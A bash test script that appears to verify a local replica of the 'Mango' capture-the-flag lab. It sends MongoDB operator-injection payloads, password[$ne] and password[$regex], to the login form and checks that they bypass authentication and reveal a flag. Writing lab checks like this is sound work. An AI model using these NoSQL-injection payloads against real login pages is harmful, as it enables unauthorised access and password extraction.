#!/bin/bash
set -euo pipefail

target="${1:-http://127.0.0.1:18080}"
tmp="$(mktemp -d)"
trap 'rm -rf "$tmp"' EXIT
web_flag="$(python3 -c 'import json; print(json.load(open("labs/htb-mango/flags/releases/1.0.0.json"))["flags"]["web"])')"

login_with_operator() {
    local label="$1"
    local operator_field="$2"
    local value="$3"
    local expected="$4"
    local jar="$tmp/$label.cookies"
    local headers="$tmp/$label.headers"
    local body="$tmp/$label.body"

    local status
    status="$(curl -sS -D "$headers" -o "$body" -w '%{http_code}' \
        -c "$jar" -b "$jar" \
        -H 'Host: staging-order.mango.ttp' \
        --data-urlencode 'username=admin' \
        --data-urlencode "$operator_field=$value" \
        --data-urlencode 'login=login' \
        "$target/")"

    if [[ "$expected" == "success" ]]; then
        test "$status" = "302"
        grep -qi '^Location: home.php' "$headers"
        curl -fsS -b "$jar" -H 'Host: staging-order.mango.ttp' \
            "$target/home.php" | grep -Fq "$web_flag"
    else
        test "$status" = "200"
        ! grep -qi '^Location: home.php' "$headers"
    fi
}

login_with_operator "ne-bypass" 'password[$ne]' 'not-the-real-password' "success"
login_with_operator "regex-match" 'password[$regex]' '^t9K' "success"
login_with_operator "regex-miss" 'password[$regex]' '^not-a-prefix' "failure"

echo 'Mango MongoDB $ne and $regex behavior passed'
